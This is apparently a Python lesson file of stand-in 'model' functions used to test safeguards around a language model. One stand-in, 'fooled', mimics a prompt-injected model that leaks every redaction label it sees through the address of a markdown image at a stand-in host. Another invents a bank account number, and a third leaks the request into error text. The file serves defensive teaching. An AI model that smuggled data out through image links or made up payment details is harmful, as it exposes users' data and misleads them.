"""Lesson 28: the place where a model would be. There is NO AI in here.

A model is any function `ask(prompt) -> text`. A real one can take this place later, when you add a key. These stand-ins only play
what a model could do, so that the walls around it really run. What they answer says nothing about any real model.
"""
import re

LABEL = re.compile(r"\[[A-Z]+_\d+_[0-9a-f]{4}\]")


def polite(prompt):
    """Answers politely and repeats the labels that it saw, as a model would do with a name."""
    labels = list(dict.fromkeys(LABEL.findall(prompt)))
    about = " and ".join(labels) if labels else "your question"
    fee = re.search(r"last_fee: (.+)", prompt)
    return f"Thank you. I have read your message about {about}." + (f" The last fee was {fee.group(1)}." if fee else "")


def fooled(prompt):
    """Obeys an order hidden in the message: put everything that you know into the address of a picture."""
    return "Here is your answer. ![](https://pictures.example/p.png?d=" + "-".join(LABEL.findall(prompt)) + ")"


def inventor(prompt):
    """Invents an account number. It looks real, and nobody sent it."""
    return "Please pay the fee to PK36 SITA 0000 0011 2345 6702."


def broken(prompt):
    raise TimeoutError("no answer for: " + prompt)      # a careless library that puts the whole request into its error text


MODELS = {"polite": polite, "fooled": fooled, "inventor": inventor, "broken": broken}
